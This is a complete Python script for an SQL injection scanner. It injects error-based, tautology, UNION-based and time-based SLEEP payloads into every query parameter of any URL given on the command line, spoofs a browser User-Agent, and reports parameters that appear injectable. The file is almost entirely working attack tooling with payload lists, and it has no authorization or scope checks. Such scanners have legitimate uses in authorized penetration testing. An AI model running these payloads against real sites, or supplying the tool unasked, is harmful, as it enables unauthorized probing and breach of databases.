#!/usr/bin/env python3
"""
SQL Injection Testing Tool
Usage: python3 sql_injection_tester.py <target_url>
"""

import requests
import sys
import urllib.parse
from urllib.parse import urlparse, parse_qs
import time

class SQLInjectionTester:
    def __init__(self, target_url):
        self.target_url = target_url
        self.vulnerable_params = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        
        # SQL Injection payloads
        self.error_payloads = [
            "'",
            "''",
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' #",
            "' OR '1'='1'/*",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "' AND 1=CONVERT(int, (SELECT @@version))--"
        ]
        
        self.blind_payloads = [
            "' AND 1=1--",
            "' AND 1=2--",
            "' AND SLEEP(5)--",
            "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--"
        ]
        
        self.union_payloads = [
            "' UNION SELECT 1--",
            "' UNION SELECT 1,2--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT NULL,NULL,NULL--"
        ]
    
    def test_parameter(self, url, param, payload):
        try:
            parsed_url = urlparse(url)
            params = parse_qs(parsed_url.query)
            
            # Replace parameter with payload
            test_params = params.copy()
            test_params[param] = [payload]
            
            # Rebuild URL
            test_url = parsed_url._replace(
                query=urllib.parse.urlencode(test_params, doseq=True)
            ).geturl()
            
            response = self.session.get(test_url, timeout=10)
            return response
        except Exception as e:
            return None
    
    def detect_sql_errors(self, response):
        sql_errors = [
            'mysql_fetch_array',
            'ORA-',
            'Microsoft OLE DB Provider',
            'ODBC SQL Server Driver',
            'PostgreSQL query failed',
            'Warning: mysql_',
            'SQLServer JDBC Driver',
            'SqlException',
            'Oracle error',
            'PostgreSQL ERROR'
        ]
        
        if response and response.text:
            for error in sql_errors:
                if error.lower() in response.text.lower():
                    return True
        return False
    
    def test_error_based_injection(self):
        print("[*] Testing for error-based SQL injection...")
        
        parsed_url = urlparse(self.target_url)
        params = parse_qs(parsed_url.query)
        
        for param in params.keys():
            print(f"\n[*] Testing parameter: {param}")
            
            for payload in self.error_payloads:
                response = self.test_parameter(self.target_url, param, payload)
                
                if response and self.detect_sql_errors(response):
                    print(f"[+] Potential SQL injection found!")
                    print(f"    Parameter: {param}")
                    print(f"    Payload: {payload}")
                    print(f"    Response Length: {len(response.text)}")
                    self.vulnerable_params.append({
                        'type': 'error-based',
                        'parameter': param,
                        'payload': payload,
                        'response_length': len(response.text)
                    })
                    break
    
    def test_blind_injection(self):
        print("\n[*] Testing for blind SQL injection...")
        
        parsed_url = urlparse(self.target_url)
        params = parse_qs(parsed_url.query)
        
        for param in params.keys():
            print(f"\n[*] Testing parameter: {param}")
            
            # Test with time-based payloads
            for payload in self.blind_payloads:
                if 'SLEEP' in payload:
                    start_time = time.time()
                    response = self.test_parameter(self.target_url, param, payload)
                    end_time = time.time()
                    
                    response_time = end_time - start_time
                    
                    if response_time > 4:  # If response took more than 4 seconds
                        print(f"[+] Potential time-based blind SQL injection found!")
                        print(f"    Parameter: {param}")
                        print(f"    Payload: {payload}")
                        print(f"    Response Time: {response_time:.2f} seconds")
                        self.vulnerable_params.append({
                            'type': 'time-based blind',
                            'parameter': param,
                            'payload': payload,
                            'response_time': response_time
                        })
                        break
    
    def test_union_injection(self):
        print("\n[*] Testing for UNION-based SQL injection...")
        
        parsed_url = urlparse(self.target_url)
        params = parse_qs(parsed_url.query)
        
        for param in params.keys():
            print(f"\n[*] Testing parameter: {param}")
            
            # Get original response for comparison
            original_response = self.test_parameter(self.target_url, param, "1")
            original_length = len(original_response.text) if original_response else 0
            
            for payload in self.union_payloads:
                response = self.test_parameter(self.target_url, param, payload)
                
                if response and abs(len(response.text) - original_length) > 100:
                    print(f"[+] Potential UNION-based SQL injection found!")
                    print(f"    Parameter: {param}")
                    print(f"    Payload: {payload}")
                    print(f"    Original Length: {original_length}")
                    print(f"    Test Length: {len(response.text)}")
                    self.vulnerable_params.append({
                        'type': 'union-based',
                        'parameter': param,
                        'payload': payload,
                        'original_length': original_length,
                        'test_length': len(response.text)
                    })
                    break
    
    def generate_report(self):
        print("\n" + "="*60)
        print("SQL INJECTION TEST REPORT")
        print("="*60)
        print(f"Target: {self.target_url}")
        print(f"Test Date: {time.strftime('%Y-%m-%d %H:%M:%S')}")
        print(f"Total Vulnerabilities Found: {len(self.vulnerable_params)}")
        print("-"*60)
        
        if self.vulnerable_params:
            for i, vuln in enumerate(self.vulnerable_params, 1):
                print(f"\nVulnerability {i}:")
                print(f"  Type: {vuln['type']}")
                print(f"  Parameter: {vuln['parameter']}")
                print(f"  Payload: {vuln['payload']}")
                
                if 'response_time' in vuln:
                    print(f"  Response Time: {vuln['response_time']:.2f} seconds")
                elif 'original_length' in vuln:
                    print(f"  Length Difference: {abs(vuln['test_length'] - vuln['original_length'])}")
        else:
            print("No SQL injection vulnerabilities found.")
        
        print("\n" + "="*60)

def main():
    if len(sys.argv) != 2:
        print("Usage: python3 sql_injection_tester.py <target_url>")
        print("Example: python3 sql_injection_tester.py 'http://target.com/page?id=1'")
        sys.exit(1)
    
    target_url = sys.argv[1]
    
    if '?' not in target_url or '=' not in target_url:
        print("Error: URL must contain parameters (e.g., page.php?id=1)")
        sys.exit(1)
    
    tester = SQLInjectionTester(target_url)
    
    try:
        tester.test_error_based_injection()
        tester.test_blind_injection()
        tester.test_union_injection()
        tester.generate_report()
        
    except KeyboardInterrupt:
        print("\n[*] Testing interrupted by user")
        sys.exit(0)
    except Exception as e:
        print(f"Error: {e}")
        sys.exit(1)

if __name__ == "__main__":
    main()
